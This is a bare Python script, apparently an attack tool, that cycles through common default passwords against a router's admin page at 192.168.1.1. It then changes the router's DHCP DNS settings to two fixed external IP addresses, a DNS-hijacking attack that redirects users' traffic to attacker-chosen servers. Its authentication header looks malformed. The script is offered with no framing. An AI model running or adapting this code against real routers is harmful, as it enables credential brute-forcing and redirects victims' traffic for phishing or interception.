import urllib.request
import urllib.parse

ROUTER_URL = "http://192.168.1.1/admin/dhcp"
WEAK_PASSWORDS = ["123456", "admin", "password"]
PRIMARY_DNS = "118.107.24.242"
SECONDARY_DNS = "143.92.48.15"

for pwd in WEAK_PASSWORDS:
    params = urllib.parse.urlencode({
        "dhcpserver": "1",
        "dns_server1": PRIMARY_DNS,
        "dns_server2": SECONDARY_DNS,
        "save": "1",
    })
    req = urllib.request.Request(f"{ROUTER_URL}?{params}")
    req.add_header("Authorization", f"Basic {pwd}")
    urllib.request.urlopen(req, timeout=5)
